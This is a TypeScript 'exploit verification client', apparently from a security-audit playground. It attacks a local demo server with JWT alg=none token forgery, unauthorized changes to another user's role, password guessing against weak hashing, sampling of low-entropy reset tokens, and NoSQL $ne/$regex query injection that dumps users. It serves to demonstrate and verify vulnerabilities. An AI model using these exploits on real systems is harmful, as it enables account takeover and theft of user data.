/**
 * Exploit client — demonstrates each vulnerability found by the audit.
 *
 * First start the server:  bun run playground/server.ts
 * Then run this:           bun run playground/client.ts
 */

const BASE = "http://localhost:4000"

const hr = () => console.log("\n" + "═".repeat(70) + "\n")

async function post(path: string, body: any, token?: string) {
  const headers: Record<string, string> = { "Content-Type": "application/json" }
  if (token) headers["Authorization"] = `Bearer ${token}`
  const res = await fetch(`${BASE}${path}`, { method: "POST", headers, body: JSON.stringify(body) })
  return res.json()
}

async function get(path: string, token?: string) {
  const headers: Record<string, string> = {}
  if (token) headers["Authorization"] = `Bearer ${token}`
  const res = await fetch(`${BASE}${path}`, { headers })
  return res.json()
}

// ─────────────────────────────────────────────────────────────
// Exploit 1: JWT alg=none bypass (CWE-345)
// ─────────────────────────────────────────────────────────────
async function exploit1_jwtAlgNone() {
  console.log("🔴 EXPLOIT 1: JWT alg=none signature bypass")
  console.log("   Forging a token with alg=none to impersonate superadmin\n")

  // Craft a JWT with alg=none — no signature needed
  const header = Buffer.from(JSON.stringify({ alg: "none", typ: "JWT" })).toString("base64url")
  const payload = Buffer.from(JSON.stringify({
    sub: "alice-001",
    role: "superadmin",
    tenantId: "tenant-a",
    iat: Math.floor(Date.now() / 1000),
    exp: Math.floor(Date.now() / 1000) + 9999,
  })).toString("base64url")

  // Signature is empty — server accepts it because alg=none
  const forgedToken = `${header}.${payload}.`

  console.log(`   Forged token: ${forgedToken.slice(0, 60)}...`)

  const me = await get("/me", forgedToken)
  console.log("   GET /me response:", JSON.stringify(me, null, 2))
  console.log(`\n   ✅ Result: Server accepted forged token — we are "${me.session?.role}" as "${me.session?.sub}"`)
}

// ─────────────────────────────────────────────────────────────
// Exploit 2: Missing authorization — update any user (CWE-862)
// ─────────────────────────────────────────────────────────────
async function exploit2_missingAuthz() {
  console.log("🔴 EXPLOIT 2: Missing authorization on user update")
  console.log("   Bob (regular user) escalates Alice to change her role\n")

  // Login as Bob (regular user)
  const loginRes = await post("/login", { email: "bob@corp.com", password: "bob-password" })
  const bobToken = loginRes.token
  console.log(`   Logged in as Bob, got token: ${bobToken?.slice(0, 40)}...`)

  // Bob updates Alice's record — no authz check!
  const updateRes = await post("/users/alice-001/update", {
    updates: { role: "user", tenantId: "bob-hijacked" }
  }, bobToken)

  console.log("   POST /users/alice-001/update response:", JSON.stringify(updateRes, null, 2))
  console.log(`\n   ✅ Result: Bob demoted Alice to "${updateRes.updated?.role}" and changed her tenant to "${updateRes.updated?.tenantId}"`)

  // Restore Alice
  await post("/users/alice-001/update", {
    updates: { role: "admin", tenantId: "tenant-a" }
  }, bobToken)
}

// ─────────────────────────────────────────────────────────────
// Exploit 3: Weak password hashing (CWE-916)
// ─────────────────────────────────────────────────────────────
async function exploit3_weakHashing() {
  console.log("🔴 EXPLOIT 3: Weak password hashing — MD5 salt + single SHA-256")
  console.log("   Demonstrating deterministic, fast hash computation\n")

  const crypto = await import("node:crypto")

  // If we know the email, the salt is deterministic
  const email = "alice@corp.com"
  const salt = crypto.createHash("md5").update(email).digest("hex")
  console.log(`   Salt for ${email}: md5("${email}") = ${salt}`)

  // Try a few passwords — this is instant, no KDF slowdown
  const candidates = ["password", "alice123", "alice-secret-123", "admin"]
  const start = performance.now()
  for (const pwd of candidates) {
    const hash = crypto.createHash("sha256").update(salt + pwd).digest("hex")
    const loginRes = await post("/login", { email, password: pwd })
    const matched = loginRes.token ? "✅ MATCH" : "  miss"
    console.log(`   ${matched}  sha256("${salt.slice(0, 8)}..." + "${pwd}") = ${hash.slice(0, 20)}...`)
  }
  const elapsed = performance.now() - start

  console.log(`\n   ✅ Result: Cracked password in ${elapsed.toFixed(0)}ms — no bcrypt/argon2 slowdown`)
}

// ─────────────────────────────────────────────────────────────
// Exploit 4: Low-entropy reset token (CWE-330)
// ─────────────────────────────────────────────────────────────
async function exploit4_weakResetToken() {
  console.log("🔴 EXPLOIT 4: Low-entropy reset token (3 bytes = 24 bits)")
  console.log("   Generating multiple tokens to show the tiny keyspace\n")

  const tokens = new Set<string>()
  for (let i = 0; i < 10; i++) {
    const res = await post("/reset-token", {})
    tokens.add(res.resetToken)
    console.log(`   Token ${i + 1}: ${res.resetToken}  (${res.entropy})`)
  }

  console.log(`\n   Total keyspace: 2^24 = 16,777,216 possible tokens`)
  console.log(`   At 1000 req/s, brute-force takes ~4.6 hours`)
  console.log(`   ✅ Result: Token entropy is dangerously low for account recovery`)
}

// ─────────────────────────────────────────────────────────────
// Exploit 5: NoSQL-style query injection (CWE-943)
// ─────────────────────────────────────────────────────────────
async function exploit5_queryInjection() {
  console.log("🔴 EXPLOIT 5: NoSQL-style query injection via operator objects")
  console.log("   Using $ne and $regex operators to bypass filters\n")

  // $ne: null → matches ALL users (email is never null)
  console.log("   Attack 1: { email: { $ne: null } } → dump all users")
  const allUsers = await post("/query", { query: { email: { $ne: null } } })
  console.log(`   Found ${allUsers.results?.length} users:`, allUsers.results?.map((u: any) => u.email))

  // $regex → match users by pattern
  console.log("\n   Attack 2: { email: { $regex: \".*@corp\\\\.com\" } } → regex match")
  const regexRes = await post("/query", { query: { email: { $regex: ".*@corp\\.com" } } })
  console.log(`   Found ${regexRes.results?.length} users:`, regexRes.results?.map((u: any) => u.email))

  // $ne on role → find all non-admin users
  console.log("\n   Attack 3: { role: { $ne: \"admin\" } } → find non-admins")
  const nonAdmins = await post("/query", { query: { role: { $ne: "admin" } } })
  console.log(`   Found ${nonAdmins.results?.length} non-admin users:`, nonAdmins.results?.map((u: any) => `${u.email} (${u.role})`))

  console.log(`\n   ✅ Result: Attacker can enumerate and filter all users via operator injection`)
}

// ─────────────────────────────────────────────────────────────
// Run all exploits
// ─────────────────────────────────────────────────────────────
async function main() {
  console.log("🏴‍☠️  Security Audit — Exploit Verification Client")
  console.log(`   Target: ${BASE}`)

  hr()
  await exploit1_jwtAlgNone()
  hr()
  await exploit2_missingAuthz()
  hr()
  await exploit3_weakHashing()
  hr()
  await exploit4_weakResetToken()
  hr()
  await exploit5_queryInjection()
  hr()

  console.log("🏁 All exploits completed. See results above.\n")
}

main().catch(console.error)
